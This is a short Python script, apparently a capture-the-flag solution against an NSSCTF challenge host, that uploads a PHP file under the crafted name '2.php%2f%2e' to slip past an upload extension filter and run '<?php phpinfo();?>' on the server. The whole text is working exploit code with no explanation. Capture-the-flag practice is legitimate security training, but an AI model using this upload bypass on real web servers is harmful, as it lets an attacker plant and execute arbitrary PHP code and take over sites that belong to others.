import requests

url = 'http://node5.anna.nssctf.cn:27889/'
file_ = "<?php phpinfo();?>"
file_n = '2.php%2f%2e'
file_1 = {'file':(file_n, file_)}
res = requests.post(url, files=file_1)
print(res.text)